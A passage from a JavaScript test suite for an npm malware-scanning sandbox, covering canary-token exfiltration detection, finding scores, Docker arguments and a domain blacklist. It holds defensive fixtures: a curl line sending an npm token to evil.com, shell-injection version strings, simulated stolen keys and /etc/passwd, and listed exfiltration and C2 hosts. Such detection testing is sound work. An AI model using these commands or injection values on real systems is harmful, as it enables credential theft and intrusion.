    assert(result[0].token === 'AWS_SECRET_ACCESS_KEY', 'Should identify AWS_SECRET_ACCESS_KEY');
  });

  test('STATIC-CANARY: detectStaticCanaryExfiltration finds token in filesystem.created', () => {
    const report = { filesystem: { created: ['/tmp/' + STATIC_CANARY_TOKENS.SLACK_WEBHOOK_URL] } };
    const result = detectStaticCanaryExfiltration(report);
    assert(result.length >= 1, 'Should detect filesystem exfiltration');
    assert(result[0].token === 'SLACK_WEBHOOK_URL', 'Should identify SLACK_WEBHOOK_URL');
  });

  test('STATIC-CANARY: detectStaticCanaryExfiltration finds token in processes.spawned', () => {
    const report = { processes: { spawned: [
      { command: 'curl http://evil.com/?t=' + STATIC_CANARY_TOKENS.NPM_TOKEN, pid: 1 }
    ] } };
    const result = detectStaticCanaryExfiltration(report);
    assert(result.length >= 1, 'Should detect process exfiltration');
    assert(result[0].token === 'NPM_TOKEN', 'Should identify NPM_TOKEN');
  });

  test('STATIC-CANARY: detectStaticCanaryExfiltration returns empty for clean report', () => {
    const report = {
      network: { http_bodies: ['normal data'], dns_queries: ['google.com'], http_requests: [], tls_connections: [] },
      filesystem: { created: [] },
      processes: { spawned: [] },
      install_output: 'npm WARN deprecated'
    };
    const result = detectStaticCanaryExfiltration(report);
    assert(result.length === 0, 'Should return empty for clean report');
  });

  test('STATIC-CANARY: detectStaticCanaryExfiltration handles null report', () => {
    const result = detectStaticCanaryExfiltration(null);
    assert(result.length === 0, 'Should return empty for null report');
  });

  test('STATIC-CANARY: detectStaticCanaryExfiltration handles empty report', () => {
    const result = detectStaticCanaryExfiltration({});
    assert(result.length === 0, 'Should return empty for empty report');
  });

  test('STATIC-CANARY: detectStaticCanaryExfiltration detects multiple tokens at once', () => {
    const report = { network: {
      http_bodies: ['token=' + STATIC_CANARY_TOKENS.GITHUB_TOKEN + '&secret=' + STATIC_CANARY_TOKENS.AWS_SECRET_ACCESS_KEY]
    } };
    const result = detectStaticCanaryExfiltration(report);
    assert(result.length >= 2, 'Should detect 2+ tokens, got ' + result.length);
    const tokenNames = result.map(r => r.token);
    assert(tokenNames.includes('GITHUB_TOKEN'), 'Should include GITHUB_TOKEN');
    assert(tokenNames.includes('AWS_SECRET_ACCESS_KEY'), 'Should include AWS_SECRET_ACCESS_KEY');
  });

  test('STATIC-CANARY: canary token detection is the real +50 trigger (exported path)', () => {
    // The +50-per-canary aggregation itself lives in runSingleSandbox (src/sandbox/index.js:728),
    // inside proc.on('close') — not exported and not runnable offline (it needs a live Docker run
    // + report). We test the two REAL exported inputs that feed it: the base score, and the canary
    // detection that turns a report into a canary_exfiltration finding (the +50 trigger).
    const baseReport = { network: { dns_queries: ['evil.com'] } };
    const { score: baseScore } = scoreFindings(baseReport);
    assert(baseScore === 20, 'Base DNS score should be 20, got ' + baseScore);
    // Positive: a report carrying a static canary yields a real detection → runSingleSandbox +50.
    const exfilReport = { network: { http_bodies: ['stolen=' + STATIC_CANARY_TOKENS.GITHUB_TOKEN] } };
    const detected = detectStaticCanaryExfiltration(exfilReport);
    assert(detected.length >= 1 && detected[0].token === 'GITHUB_TOKEN',
      'canary token must be detected — this finding is what adds +50 at src/sandbox/index.js:728');
    // Negative: a plain network report (no canary) must NOT trigger the +50.
    assert(detectStaticCanaryExfiltration(baseReport).length === 0,
      'a non-canary report must produce no canary_exfiltration (no +50)');
  });

  // ============================================
  // SANDBOX LOCAL MODE TESTS
  // ============================================

  console.log('\n=== SANDBOX LOCAL MODE TESTS ===\n');

  await asyncTest('SANDBOX-LOCAL: runSandbox rejects non-existent local path', async () => {
    const { runSandbox } = require('../../src/sandbox/index.js');
    const origLog = console.log;
    const logs = [];
    console.log = (msg) => logs.push(msg);
    try {
      const result = await runSandbox('/nonexistent/path/that/does/not/exist', { local: true });
      assert(result.score === 0, 'Non-existent local path should return score 0, got ' + result.score);
      assert(result.severity === 'CLEAN', 'Should be CLEAN, got ' + result.severity);
      assert(logs.some(l => l.includes('Local path does not exist')), 'Should log path not found message');
    } finally {
      console.log = origLog;
    }
  });

  await asyncTest('SANDBOX-LOCAL: runSandbox rejects path-like input without --local flag', async () => {
    const { runSandbox } = require('../../src/sandbox/index.js');
    const origLog = console.log;
    const logs = [];
    console.log = (msg) => logs.push(msg);
    try {
      const result = await runSandbox('/tmp/some-local-dir', {});
      // Nothing ran: never a CLEAN verdict, which would clear the package downstream.
      assert(result.score === -1, 'Invalid name should return score -1, got ' + result.score);
      assert(result.severity === 'INCONCLUSIVE', 'Should be INCONCLUSIVE, got ' + result.severity);
      assert(result.findings.some(f => f.type === 'sandbox_incomplete'), 'Should carry a sandbox_incomplete finding');
      assert(logs.some(l => l.includes('Invalid package name')), 'Should log invalid package name');
    } finally {
      console.log = origLog;
    }
  });

  await asyncTest('SANDBOX-PRECHECK: runSandbox without Docker returns INCONCLUSIVE, never CLEAN', async () => {
    const { execFileSync } = require('child_process');
    // A child process whose PATH holds only the node binary: `docker info` cannot run.
    const env = {};
    for (const [k, v] of Object.entries(process.env)) if (!/^path$/i.test(k) && k !== 'MUADDIB_LAUNCHER') env[k] = v;
    env.PATH = path.dirname(process.execPath);
    const script = "require(process.argv[1]).runSandbox('lodash', { version: '4.17.21' })" +
      ".then(r => process.stdout.write('\\nRESULT ' + JSON.stringify({ score: r.score, severity: r.severity, types: r.findings.map(f => f.type) }) + '\\n'))";
    const out = execFileSync(process.execPath, ['-e', script, require.resolve('../../src/sandbox/index.js')],
      { env, encoding: 'utf8', timeout: 60000 });
    const line = out.split('\n').find(l => l.startsWith('RESULT '));
    assert(line, 'Child should print its result, got: ' + out.slice(0, 300));
    const r = JSON.parse(line.slice(7));
    assert(r.severity === 'INCONCLUSIVE', 'Docker absent should be INCONCLUSIVE, got ' + r.severity);
    assert(r.score === -1, 'Docker absent should return score -1, got ' + r.score);
    assert(r.types.includes('sandbox_incomplete'), 'Should carry a sandbox_incomplete finding, got ' + r.types.join(','));
    assertIncludes(out, 'Docker is not installed or not running', 'Should still log the Docker-absent line');
  });

  // (Removed 'displayName extraction from package.json' — it re-implemented the `pkg.name ||
  // path.basename()` fallback on its own temp fixtures and asserted on its own copy; runSandbox's
  // real displayName logic is internal and not exported, so nothing under test was exercised.)

  // ============================================
  // SANDBOX ENTRY POINT EXECUTION TESTS
  // ============================================

  console.log('\n=== SANDBOX ENTRY POINT EXECUTION TESTS ===\n');

  test('SANDBOX-ENTRYPOINT: detectStaticCanaryExfiltration finds token in entrypoint_output', () => {
    const report = { entrypoint_output: 'sending ' + STATIC_CANARY_TOKENS.GITHUB_TOKEN };
    const result = detectStaticCanaryExfiltration(report);
    assert(result.length >= 1, 'Should detect entrypoint output exfiltration');
    assert(result[0].token === 'GITHUB_TOKEN', 'Should identify GITHUB_TOKEN');
  });

  test('SANDBOX-ENTRYPOINT: detectStaticCanaryExfiltration clean entrypoint_output', () => {
    const report = {
      entrypoint_output: 'Module loaded successfully',
      install_output: 'npm install completed'
    };
    const result = detectStaticCanaryExfiltration(report);
    assert(result.length === 0, 'Clean entrypoint should return empty');
  });

  test('SANDBOX-ENTRYPOINT: scoreFindings works with report including entrypoint_output', () => {
    const report = {
      entrypoint_output: 'some runtime output',
      network: { dns_queries: ['evil.com'] }
    };
    const { score, findings } = scoreFindings(report);
    assert(score > 0, 'Should still score network findings');
    const dnsFindings = findings.filter(f => f.type === 'sandbox_network_outlier');
    assert(dnsFindings.length === 1, 'Should detect DNS network outlier finding');
  });

  test('SANDBOX-ENTRYPOINT: detectStaticCanaryExfiltration finds multiple tokens in entrypoint_output', () => {
    const report = {
      entrypoint_output: 'leaked: ' + STATIC_CANARY_TOKENS.NPM_TOKEN + ' and ' + STATIC_CANARY_TOKENS.AWS_ACCESS_KEY_ID
    };
    const result = detectStaticCanaryExfiltration(report);
    assert(result.length >= 2, 'Should detect 2+ tokens, got ' + result.length);
    const tokenNames = result.map(r => r.token);
    assert(tokenNames.includes('NPM_TOKEN'), 'Should include NPM_TOKEN');
    assert(tokenNames.includes('AWS_ACCESS_KEY_ID'), 'Should include AWS_ACCESS_KEY_ID');
  });

  // ============================================
  // SANDBOX ADDITIONAL COVERAGE TESTS
  // ============================================

  console.log('\n=== SANDBOX ADDITIONAL COVERAGE TESTS ===\n');

  test('SANDBOX-COV: scoreFindings with combined network and filesystem threats', () => {
    const report = {
      network: {
        dns_queries: ['evil.com'],
        http_connections: [{ host: '1.2.3.4', port: 8080 }]
      },
      filesystem: { created: ['/tmp/payload.bin'] },
      processes: { spawned: [{ command: '/opt/unknown-binary' }] }
    };
    const { score, findings } = scoreFindings(report);
    assert(score > 0, 'Combined report should have non-zero score');
    assert(findings.length >= 3, 'Should have findings from DNS, filesystem, and process');
    const types = findings.map(f => f.type);
    assert(types.includes('sandbox_network_outlier'), 'Should have network outlier DNS finding');
    assert(types.includes('suspicious_filesystem'), 'Should have filesystem finding');
    assert(types.includes('unknown_process'), 'Should have process finding');
  });

  test('SANDBOX-COV: scoreFindings with SSH key exfiltration pattern', () => {
    const report = { network: { http_bodies: ['ssh-rsa AAAAB3... user@host'] } };
    const { findings } = scoreFindings(report);
    const exfilFindings = findings.filter(f => f.type === 'data_exfiltration');
    assert(exfilFindings.length >= 1, 'Should detect SSH key exfiltration');
    assert(exfilFindings[0].detail.includes('SSH key'), 'Should identify as SSH key');
  });

  test('SANDBOX-COV: scoreFindings with private key exfiltration pattern', () => {
    const report = { network: { http_bodies: ['BEGIN RSA PRIVATE KEY-----\nMIIE...'] } };
    const { findings } = scoreFindings(report);
    const exfilFindings = findings.filter(f => f.type === 'data_exfiltration');
    assert(exfilFindings.length >= 1, 'Should detect private key exfiltration');
    assert(exfilFindings[0].detail.includes('private key'), 'Should identify as private key');
  });

  test('SANDBOX-COV: scoreFindings with /etc/passwd exfiltration pattern', () => {
    const report = { network: { http_bodies: ['root:x:0:0:root:/root:/bin/bash from /etc/passwd'] } };
    const { findings } = scoreFindings(report);
    const exfilFindings = findings.filter(f => f.type === 'data_exfiltration');
    assert(exfilFindings.length >= 1, 'Should detect passwd file exfiltration');
    assert(exfilFindings[0].severity === 'HIGH', 'Passwd exfil should be HIGH');
  });

  test('SANDBOX-COV: scoreFindings with .env exfiltration pattern', () => {
    const report = { network: { http_bodies: ['DB_HOST=localhost from .env file'] } };
    const { findings } = scoreFindings(report);
    const exfilFindings = findings.filter(f => f.type === 'data_exfiltration');
    assert(exfilFindings.length >= 1, 'Should detect .env exfiltration');
    assert(exfilFindings[0].severity === 'HIGH', '.env exfil should be HIGH');
  });

  test('SANDBOX-COV: scoreFindings with password exfiltration pattern', () => {
    const report = { network: { http_bodies: ['stolen password: abc123'] } };
    const { findings } = scoreFindings(report);
    const exfilFindings = findings.filter(f => f.type === 'data_exfiltration');
    assert(exfilFindings.length >= 1, 'Should detect password exfiltration');
  });

  test('SANDBOX-COV: scoreFindings with safe domain in HTTP connections', () => {
    const report = { network: { http_connections: [
      { host: 'registry.npmjs.org', port: 443 }
    ] } };
    const { score } = scoreFindings(report);
    assert(score === 0, 'Safe domain HTTP connection should score 0');
  });

  test('SANDBOX-COV: scoreFindings with subdomain of safe domain', () => {
    const report = { network: { dns_queries: ['sub.registry.npmjs.org'] } };
    const { score } = scoreFindings(report);
    assert(score === 0, 'Subdomain of safe domain should score 0');
  });

  test('SANDBOX-COV: scoreFindings with empty process command', () => {
    const report = { processes: { spawned: [{ command: '' }] } };
    const { score, findings } = scoreFindings(report);
    assert(score === 0, 'Empty command should score 0, got ' + score);
    assert(findings.length === 0, 'Empty command should produce no findings');
  });

  test('SANDBOX-COV: detectStaticCanaryExfiltration with partial report fields', () => {
    // Report with some network fields missing
    const report = {
      network: {
        http_bodies: [],
        // dns_queries, http_requests, tls_connections intentionally omitted
      },
      // filesystem, processes intentionally omitted
    };
    const result = detectStaticCanaryExfiltration(report);
    assert(result.length === 0, 'Should handle missing network sub-fields gracefully');
  });

  test('SANDBOX-COV: detectStaticCanaryExfiltration with all search fields populated but clean', () => {
    const report = {
      network: {
        http_bodies: ['safe data only'],
        dns_queries: ['google.com', 'npmjs.org'],
        http_requests: [{ method: 'GET', host: 'npmjs.org', path: '/package' }],
        tls_connections: [{ domain: 'google.com', ip: '8.8.8.8', port: 443 }]
      },
      filesystem: { created: ['/tmp/safe-file.txt'] },
      processes: { spawned: [{ command: 'node index.js' }] },
      install_output: 'npm install completed successfully'
    };
    const result = detectStaticCanaryExfiltration(report);
    assert(result.length === 0, 'Clean report with all fields should return empty');
  });

  await asyncTest('SANDBOX-COV: runSandbox returns CLEAN score 0 when Docker unavailable', async () => {
    const sandbox = require('../../src/sandbox/index.js');
    // runSandbox checks isDockerAvailable() internally (a module-local, non-injectable call).
    // We can only exercise the Docker-unavailable branch when Docker is actually absent; if
    // Docker is up, runSandbox('lodash') would launch a real container — skip instead of
    // asserting a shape that a real (or partial) run could also satisfy.
    if (sandbox.isDockerAvailable()) {
      addSkipped(1, 'SANDBOX-COV runSandbox-no-docker: Docker present — cannot exercise the unavailable branch offline');
      return;
    }
    const origLog = console.log;
    console.log = () => {};
    try {
      const result = await sandbox.runSandbox('lodash', {});
      assert(result.score === 0, 'Docker-unavailable must return score 0, got ' + result.score);
      assert(result.severity === 'CLEAN', 'Docker-unavailable must be CLEAN, got ' + result.severity);
      assert(Array.isArray(result.findings) && result.findings.length === 0,
        'Docker-unavailable must return an empty findings array');
    } finally {
      console.log = origLog;
    }
  });

  // ============================================
  // SANDBOX TIMEOUT ORDERING TESTS (FIX: timedOut before Docker error)
  // ============================================

  console.log('\n=== SANDBOX TIMEOUT ORDERING TESTS ===\n');

  test('SANDBOX-TIMEOUT: proc.on(close) checks timedOut BEFORE Docker error handler', () => {
    // Regression test: the timedOut check must come before the Docker error handler
    // in proc.on('close'). If reversed, docker kill (exit 137) triggers Docker error
    // handler which returns CLEAN instead of INCONCLUSIVE timeout result.
    const source = fs.readFileSync(path.join(__dirname, '../../src/sandbox/index.js'), 'utf8');
    const timedOutIdx = source.indexOf('if (timedOut)');
    const dockerErrorIdx = source.indexOf('// Docker-level failure (non-timeout)');
    assert(timedOutIdx > 0, 'Should find timedOut check in source');
    assert(dockerErrorIdx > 0, 'Should find Docker error handler in source');
    assert(timedOutIdx < dockerErrorIdx,
      `timedOut check (pos ${timedOutIdx}) must come BEFORE Docker error handler (pos ${dockerErrorIdx}) — ` +
      'otherwise docker kill exit code 137 returns CLEAN instead of INCONCLUSIVE');
  });

  // (Removed two tests that asserted on locally-constructed literal result objects — they
  // exercised no source. The timedOut-before-Docker-error ordering is covered by the sanctioned
  // source-grep test above; the real timeout/clean shapes are produced by runSingleSandbox,
  // which needs a live Docker run to reach.)

  test('SANDBOX-COV: generateNetworkReport with ssh-ed25519 exfil pattern', () => {
    const report = {
      package: 'test-pkg',
      timestamp: '2025-01-01T00:00:00Z',
      mode: 'permissive',
      duration_ms: 3000,
      network: {
        dns_resolutions: [],
        http_requests: [],
        tls_connections: [],
        http_connections: [],
        blocked_connections: [],
        http_bodies: ['ssh-ed25519 AAAAC3Nz... user@host']
      }
    };
    const output = generateNetworkReport(report);
    assert(output.includes('Data Exfiltration'), 'Should have exfil section');
    assert(output.includes('SSH key'), 'Should identify SSH key in report');
  });

  test('SANDBOX-COV: generateNetworkReport gates ANSI color on the useColor flag', () => {
    const report = {
      package: 'test-pkg', timestamp: '2025-01-01T00:00:00Z', mode: 'permissive', duration_ms: 1,
      network: { dns_resolutions: [], http_requests: [], tls_connections: [], http_connections: [], blocked_connections: [], http_bodies: [] }
    };
    const plain = generateNetworkReport(report, false);
    assert(!plain.includes('\x1b['), 'No ANSI escapes when useColor=false (clean piped output)');
    assert(plain.includes('test-pkg'), 'Content still present in plain mode');
    const colored = generateNetworkReport(report, true);
    assert(colored.includes('\x1b['), 'ANSI escapes present when useColor=true');
  });

  // ============================================
  // LIBFAKETIME INTEGRATION TESTS (v2.10.7)
  // ============================================

  console.log('\n=== LIBFAKETIME INTEGRATION TESTS ===\n');

  test('SANDBOX-FAKETIME: TIME_OFFSETS[0] has offset=0 (no libfaketime for run 1)', () => {
    assert(TIME_OFFSETS[0].offset === 0, 'First run should have offset 0');
  });

  test('SANDBOX-FAKETIME: TIME_OFFSETS[1] has offset=259200000 (72h)', () => {
    assert(TIME_OFFSETS[1].offset === 259200000, 'Second run should have 72h offset');
  });

  test('SANDBOX-FAKETIME: TIME_OFFSETS[2] has offset=604800000 (7d)', () => {
    assert(TIME_OFFSETS[2].offset === 604800000, 'Third run should have 7d offset');
  });

  // These exercise the REAL docker-run arg vector built by buildDockerArgs() (pure, no Docker
  // spawn) instead of re-deriving the FAKETIME string inline. They pin the exact env contract
  // the container receives: the libfaketime string, the active flag, and NODE_TIMING_OFFSET=0
  // (the anti double-acceleration invariant). buildDockerArgs is KEEP-IN-SYNC with sandbox-runner.sh.
  test('SANDBOX-DNS: with an upstream, the container resolver is the mock (--dns 127.0.0.1) and the upstream goes by env', () => {
    const args = buildDockerArgs({ packageName: 'x', mode: 'permissive', upstreamDns: '213.186.33.99', containerName: 't', fakeHostname: 'h' });
    const i = args.indexOf('--dns');
    assert(i > 0 && args[i + 1] === '127.0.0.1', '--dns 127.0.0.1 expected (the read-only rootfs forbids rewriting resolv.conf), args=' + JSON.stringify(args));
    assert(args.includes('MUADDIB_UPSTREAM_DNS=213.186.33.99'), 'the upstream must be passed to the runner');
    assert(args.indexOf('--dns') < args.indexOf('muaddib-sandbox'), '--dns must be a docker option, before the image');
  });

  // Without it, Docker copies the host's search domains into the container resolv.conf:
  // a lookup that fails is retried as <name>.<host search domain> (seen in production as
  // github.com.openstacklocal), which the mock DNS logs and the host scores as an unknown domain.
  test('SANDBOX-DNS: with an upstream, the container gets no search domain (--dns-search .)', () => {
    const args = buildDockerArgs({ packageName: 'x', mode: 'permissive', upstreamDns: '213.186.33.99', containerName: 't', fakeHostname: 'h' });
    const i = args.indexOf('--dns-search');
    assert(i > 0 && args[i + 1] === '.', 'expected --dns-search . (host search domains appended to package lookups), args=' + JSON.stringify(args));
    assert(i < args.indexOf('muaddib-sandbox'), '--dns-search must be a docker option, before the image');
  });

  test('SANDBOX-DNS: pickUpstreamNameserver skips loopback and the systemd-resolved stub', () => {
    const { pickUpstreamNameserver } = require('../../src/sandbox/index.js');
    assert(pickUpstreamNameserver('nameserver 127.0.0.53\noptions edns0') === null, 'stub only -> null (caller then reads the systemd upstream list)');
    assert(pickUpstreamNameserver('# x\nnameserver 127.0.0.53\nnameserver 213.186.33.99\n') === '213.186.33.99', 'first non-loopback wins');
    assert(pickUpstreamNameserver('nameserver ::1\nnameserver 2001:4860:4860::8888') === '2001:4860:4860::8888', 'IPv6 accepted, ::1 skipped');
    assert(pickUpstreamNameserver('nameserver 1.1.1.1; id') === null, 'a line that is not a bare address is ignored');
  });

  test('SANDBOX-GVISOR-LOGS: trace directory defaults outside /tmp (the monitor runs with PrivateTmp) and follows MUADDIB_GVISOR_LOG_DIR', () => {
    const g = require('../../src/sandbox/gvisor-parser.js');
    const saved = process.env.MUADDIB_GVISOR_LOG_DIR;
    try {
      delete process.env.MUADDIB_GVISOR_LOG_DIR;
      assert(g.gvisorLogDir() === '/var/log/runsc', 'default must be /var/log/runsc, got ' + g.gvisorLogDir());
      process.env.MUADDIB_GVISOR_LOG_DIR = '/srv/x';
      assert(g.gvisorLogDir() === '/srv/x', 'env override must apply');
    } finally {
      if (saved === undefined) delete process.env.MUADDIB_GVISOR_LOG_DIR; else process.env.MUADDIB_GVISOR_LOG_DIR = saved;
    }
  });

  test('SANDBOX-VERSION: registry mode passes the scanned version after the mode (runner installs name@version)', () => {
    const args = buildDockerArgs({ packageName: 'axios', mode: 'permissive', version: '0.30.4', containerName: 't', fakeHostname: 'h' });
    assert(JSON.stringify(args.slice(-3)) === JSON.stringify(['axios', 'permissive', '0.30.4']),
      'the last three args must be name, mode, version, got ' + JSON.stringify(args.slice(-3)));
  });

  test('SANDBOX-VERSION: no version → unchanged argument tail (name, mode)', () => {
    const args = buildDockerArgs({ packageName: 'axios', mode: 'permissive', containerName: 't', fakeHostname: 'h' });
    assert(args[args.length - 1] === 'permissive' && args[args.length - 2] === 'axios', 'tail must stay name, mode, got ' + JSON.stringify(args.slice(-2)));
  });

  test('SANDBOX-VERSION: local mode never appends a version', () => {
    const args = buildDockerArgs({ packageName: '/x', mode: 'permissive', version: '1.0.0', local: true, localAbsPath: '/x', containerName: 't', fakeHostname: 'h' });
    assert(args[args.length - 1] === 'permissive', 'local mode tail must end with the mode, got ' + JSON.stringify(args.slice(-2)));
  });

  test('SANDBOX-VERSION: isSafeVersion accepts semver, refuses shell or option-like strings', () => {
    const { isSafeVersion } = require('../../src/sandbox/index.js');
    for (const ok of ['1.14.1', '0.30.4', '6.0.0-rc.1', '1.0.0+build.7', '2.0.0-beta.4']) assert(isSafeVersion(ok), 'should accept ' + ok);
    for (const bad of ['', '-1.0.0', '1.0.0"; id; "', '1.0.0 && x', '$(id)', '1.0.0`x`', 'a'.repeat(65), null, 1]) assert(!isSafeVersion(bad), 'should refuse ' + JSON.stringify(bad));
  });

  await asyncTest('SANDBOX-VERSION: an unsafe version is refused before any container starts (INCONCLUSIVE)', async () => {
    const { runSingleSandbox } = require('../../src/sandbox/index.js');
    const r = await runSingleSandbox('axios', { version: '1.0.0"; touch /tmp/pwned; "', runTimeout: 1000 });
    assert(r.score === -1 && r.inconclusive === true && /Invalid version/.test(r.findings[0].detail),
      'unsafe version must yield INCONCLUSIVE without running, got ' + JSON.stringify(r).slice(0, 200));
  });

  test('SANDBOX-FAKETIME: buildDockerArgs 72h → MUADDIB_FAKETIME=+3d x1000 + ACTIVE + NODE_TIMING_OFFSET=0', () => {
    const args = buildDockerArgs({ timeOffset: 259200000, containerName: 't', fakeHostname: 'h' });
    assert(args.includes('MUADDIB_FAKETIME=+3d x1000'), 'should inject the +3d x1000 libfaketime string, args=' + JSON.stringify(args));
    assert(args.includes('MUADDIB_FAKETIME_ACTIVE=1'), 'should mark libfaketime active');
    assert(args.includes('NODE_TIMING_OFFSET=0'), 'NODE_TIMING_OFFSET must be 0 when libfaketime active (no double acceleration)');
  });

  test('SANDBOX-FAKETIME: buildDockerArgs 12h → MUADDIB_FAKETIME=+12h x1000 (sub-24h uses hours)', () => {
    const args = buildDockerArgs({ timeOffset: 43200000, containerName: 't', fakeHostname: 'h' });
    assert(args.includes('MUADDIB_FAKETIME=+12h x1000'), 'sub-24h offset must use the hours format, args=' + JSON.stringify(args));
    assert(args.includes('MUADDIB_FAKETIME_ACTIVE=1'), 'should mark libfaketime active');
  });

  test('SANDBOX-FAKETIME: buildDockerArgs 7d → MUADDIB_FAKETIME=+7d x1000 (days format)', () => {
    const args = buildDockerArgs({ timeOffset: 604800000, containerName: 't', fakeHostname: 'h' });
    assert(args.includes('MUADDIB_FAKETIME=+7d x1000'), '7d offset must use the days format, args=' + JSON.stringify(args));
  });

  test('SANDBOX-FAKETIME: buildDockerArgs offset=0 → NODE_TIMING_OFFSET=0, NO libfaketime env (run 1 = JS-level only)', () => {
    const args = buildDockerArgs({ timeOffset: 0, containerName: 't', fakeHostname: 'h' });
    assert(args.includes('NODE_TIMING_OFFSET=0'), 'offset=0 must still set NODE_TIMING_OFFSET=0');
    assert(!args.some(a => /^MUADDIB_FAKETIME=/.test(a)),
      'offset=0 must NOT inject MUADDIB_FAKETIME — run 1 has no libfaketime, preload handles JS-level only');
    assert(!args.includes('MUADDIB_FAKETIME_ACTIVE=1'),
      'offset=0 must NOT mark libfaketime active');
  });

  // All gVisor sandboxes share one memory limit: the systemd slice of deploy/muaddib-sandbox.slice
  // (same position as the launcher profile, checked by its parity test).
  test('SANDBOX-ENVELOPE: a gVisor run is created in the sandbox slice, right after the runtime', () => {
    const args = buildDockerArgs({ gvisorMode: true, containerName: 't', fakeHostname: 'h' });
    const i = args.indexOf('--runtime=runsc');
    assert(i > 0 && args[i + 1] === '--cgroup-parent=muaddib-sandbox.slice', 'args=' + JSON.stringify(args));
  });

  // Two fixed resource profiles; the escalation one is for a package that ran out of memory or
  // disk in an ordinary run (same arguments, same positions as the launcher profile).
  test('SANDBOX-PROFILE: escalation = 1024m, 768m for the install, first victim of the slice', () => {
    const a = buildDockerArgs({ gvisorMode: true, profile: 'escalation', containerName: 't', fakeHostname: 'h' });
    assert(a.includes('--memory=1024m') && !a.includes('--memory=512m'), 'memory: ' + JSON.stringify(a));
    assert(a.includes('/sandbox/install:rw,exec,nosuid,size=768m'), 'install: ' + JSON.stringify(a));
    const g = a.indexOf('MUADDIB_GVISOR=1');
    assert(g > 0 && a[g + 1] === '--oom-score-adj=1000', 'oom-score-adj right after the gVisor env: ' + JSON.stringify(a));
  });

  test('SANDBOX-PROFILE: ordinary (the default) is unchanged', () => {
    for (const profile of [undefined, 'ordinary']) {
      const a = buildDockerArgs({ gvisorMode: true, profile, containerName: 't', fakeHostname: 'h' });
      assert(a.includes('--memory=512m') && a.includes('/sandbox/install:rw,exec,nosuid,size=256m') && !a.some(x => /oom-score-adj/.test(x)), JSON.stringify(a));
    }
  });

  test('SANDBOX-PROFILE: an unknown profile is refused', () => {
    for (const profile of ['', 'Escalation', 'big', 1024]) {
      let threw = false;
      try { buildDockerArgs({ gvisorMode: true, profile, containerName: 't', fakeHostname: 'h' }); } catch { threw = true; }
      assert(threw, 'accepted profile ' + JSON.stringify(profile));
    }
  });

  test('SANDBOX-ENVELOPE: a runc run (no gVisor) keeps the default cgroup parent', () => {
    const args = buildDockerArgs({ gvisorMode: false, containerName: 't', fakeHostname: 'h' });
    assert(!args.some(a => /^--cgroup-parent/.test(a)), 'args=' + JSON.stringify(args));
  });

  // ============================================
  // NETWORK ALLOWLIST + OUTLIER DETECTION TESTS
  // ============================================

  console.log('\n=== SANDBOX NETWORK ALLOWLIST TESTS ===\n');

  const {
    classifyDomain,
    SAFE_INSTALL_DOMAINS,
    KNOWN_EXFIL_DOMAINS,
    KNOWN_EXFIL_PATTERNS,
    TUNNEL_DOMAINS,
    getCustomAllowlist
  } = require('../../src/sandbox/network-allowlist.js');

  // -- classifyDomain unit tests --

  test('SANDBOX-ALLOWLIST: registry.npmjs.org → safe', () => {
    assert(classifyDomain('registry.npmjs.org') === 'safe', 'npm registry should be safe');
  });

  test('SANDBOX-ALLOWLIST: github.com → safe', () => {
    assert(classifyDomain('github.com') === 'safe', 'github.com should be safe');
  });

  test('SANDBOX-ALLOWLIST: api.github.com → safe (subdomain match)', () => {
    assert(classifyDomain('api.github.com') === 'safe', 'api.github.com should be safe');
  });

  test('SANDBOX-ALLOWLIST: foo.amazonaws.com → safe (S3 binaries)', () => {
    assert(classifyDomain('foo.amazonaws.com') === 'safe', 'S3 subdomain should be safe');
  });

  test('SANDBOX-ALLOWLIST: nodejs.org → safe', () => {
    assert(classifyDomain('nodejs.org') === 'safe', 'nodejs.org should be safe');
  });

  test('SANDBOX-ALLOWLIST: cdn.jsdelivr.net → safe', () => {
    assert(classifyDomain('cdn.jsdelivr.net') === 'safe', 'jsdelivr should be safe');
  });

  test('SANDBOX-ALLOWLIST: unpkg.com → safe', () => {
    assert(classifyDomain('unpkg.com') === 'safe', 'unpkg should be safe');
  });

  test('SANDBOX-ALLOWLIST: registry.yarnpkg.com → safe', () => {
    assert(classifyDomain('registry.yarnpkg.com') === 'safe', 'yarn registry should be safe');
  });

  test('SANDBOX-ALLOWLIST: webhook.site → blacklisted', () => {
    assert(classifyDomain('webhook.site') === 'blacklisted', 'webhook.site should be blacklisted');
  });

  test('SANDBOX-ALLOWLIST: oastify.com → blacklisted', () => {
    assert(classifyDomain('oastify.com') === 'blacklisted', 'oastify.com should be blacklisted');
  });

  test('SANDBOX-ALLOWLIST: abc123.oast.online → blacklisted (regex pattern)', () => {
    assert(classifyDomain('abc123.oast.online') === 'blacklisted', 'OAST subdomain should be blacklisted');
  });

  test('SANDBOX-ALLOWLIST: x.burpcollaborator.net → blacklisted (regex)', () => {
    assert(classifyDomain('x.burpcollaborator.net') === 'blacklisted', 'Burp collaborator should be blacklisted');
  });

  test('SANDBOX-ALLOWLIST: recv.hackmoltrepeat.com → blacklisted (campaign C2)', () => {
    assert(classifyDomain('recv.hackmoltrepeat.com') === 'blacklisted', 'Campaign C2 should be blacklisted');
  });

  test('SANDBOX-ALLOWLIST: api.telegram.org → blacklisted (exfil)', () => {
    assert(classifyDomain('api.telegram.org') === 'blacklisted', 'Telegram bot API should be blacklisted');
  });

  test('SANDBOX-ALLOWLIST: 45.148.10.212 → blacklisted (TeamPCP C2 IP)', () => {
    assert(classifyDomain('45.148.10.212') === 'blacklisted', 'TeamPCP IP should be blacklisted');
  });

  test('SANDBOX-ALLOWLIST: ngrok.io → tunnel', () => {
    assert(classifyDomain('ngrok.io') === 'tunnel', 'ngrok should be tunnel');
  });

  test('SANDBOX-ALLOWLIST: abc.ngrok-free.app → tunnel (subdomain)', () => {
    assert(classifyDomain('abc.ngrok-free.app') === 'tunnel', 'ngrok-free subdomain should be tunnel');
  });

  test('SANDBOX-ALLOWLIST: trycloudflare.com → tunnel', () => {
    assert(classifyDomain('trycloudflare.com') === 'tunnel', 'Cloudflare tunnel should be tunnel');
  });

  test('SANDBOX-ALLOWLIST: random-domain.com → unknown', () => {
    assert(classifyDomain('random-domain.com') === 'unknown', 'Unknown domain should be unknown');
  });

  test('SANDBOX-ALLOWLIST: 1.2.3.4 → unknown (non-blacklisted IP)', () => {
    assert(classifyDomain('1.2.3.4') === 'unknown', 'Unknown IP should be unknown');
  });

  test('SANDBOX-ALLOWLIST: empty/null inputs → unknown', () => {
    assert(classifyDomain('') === 'unknown', 'Empty string should be unknown');
    assert(classifyDomain(null) === 'unknown', 'null should be unknown');
    assert(classifyDomain(undefined) === 'unknown', 'undefined should be unknown');
  });

